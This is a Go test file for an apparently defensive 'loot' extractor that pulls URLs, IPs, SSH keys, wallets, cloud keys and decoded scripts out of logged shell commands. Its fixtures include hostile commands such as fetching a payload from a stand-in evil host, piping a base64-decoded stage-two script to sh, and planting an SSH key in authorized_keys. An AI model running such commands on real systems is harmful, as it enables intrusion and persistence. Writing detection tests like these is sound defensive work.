package loot

import (
	"encoding/base64"
	"strings"
	"testing"
)

func TestExtract(t *testing.T) {
	line := `wget http://evil.example.com/payload.sh -O /tmp/x; curl http://1.2.3.4:8080/a; echo aGVsbG8gd29ybGQgdGhpcyBpcyBhIHRlc3Q= | base64 -d`
	arts := Extract(line)
	counts := map[string][]string{}
	for _, a := range arts {
		counts[a.Type] = append(counts[a.Type], a.Value)
	}
	if len(counts["url"]) != 2 {
		t.Fatalf("urls = %v", counts["url"])
	}
	if len(counts["ip"]) != 1 || counts["ip"][0] != "1.2.3.4" {
		t.Fatalf("ips = %v", counts["ip"])
	}
	if len(counts["domain"]) != 1 || counts["domain"][0] != "evil.example.com" {
		t.Fatalf("domains = %v", counts["domain"])
	}
	if len(counts["base64"]) != 1 {
		t.Fatalf("base64 = %v", counts["base64"])
	}
}

func TestExtractKeysWalletsAndDecodedURLs(t *testing.T) {
	b64 := base64.StdEncoding.EncodeToString([]byte("wget http://decoded.example.net/stage2.sh"))
	line := `echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyMockKeyMockKeyMockKeyMockKeyMockKeyMockKey operator@x" > .ssh/authorized_keys; echo ` + b64 + ` | base64 -d | sh; echo 1BoatSLRHtKNngkdXEeobR76b53LETtpyT`
	arts := Extract(line)
	got := map[string]string{}
	for _, a := range arts {
		got[a.Type+":"+a.Value] = a.Context
	}
	var hasKey, hasWallet, hasDecodedURL bool
	for k := range got {
		if strings.HasPrefix(k, "ssh_key:ssh-ed25519 ") {
			hasKey = true
		}
		if k == "wallet:1BoatSLRHtKNngkdXEeobR76b53LETtpyT" {
			hasWallet = true
		}
		if k == "url:http://decoded.example.net/stage2.sh" {
			hasDecodedURL = true
		}
	}
	if !hasKey || !hasWallet || !hasDecodedURL {
		t.Fatalf("missing artifact: key=%v wallet=%v decodedURL=%v all=%v", hasKey, hasWallet, hasDecodedURL, arts)
	}
}

func TestExtractNewArtifactTypes(t *testing.T) {
	body := `export AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE; token=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijk; curl http://[2001:db8::1]:8080/x; script=wget%20http%3A%2F%2Fform.example.org%2Fa.sh; echo d2dldCBodHRwOi8vYjY0LmV4YW1wbGUub3JnL3guc2g= | base64 -d; OPENAI=sk-1234567890abcdefghijklmnop; key=-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEAtestkeydata\n-----END RSA PRIVATE KEY-----`
	arts := Extract(body)
	got := map[string]bool{}
	for _, a := range arts {
		got[a.Type] = true
		if a.Type == "cloud_key" && !strings.HasPrefix(a.Value, "AKIA") && !strings.HasPrefix(a.Value, "sk-") {
			t.Errorf("bad cloud key: %q", a.Value)
		}
	}
	for _, typ := range []string{"ip", "jwt", "cloud_key", "private_key", "url", "decoded_script"} {
		if !got[typ] {
			t.Errorf("missing %s in %+v", typ, arts)
		}
	}
}

func TestExtractSkipsInvalidIPAndDeduplicates(t *testing.T) {
	arts := Extract("echo 999.1.1.1 http://a.com http://a.com")
	if len(arts) != 2 || arts[0].Type != "url" || arts[0].Value != "http://a.com" || arts[1].Type != "domain" || arts[1].Value != "a.com" {
		t.Fatalf("artifacts = %+v", arts)
	}
}
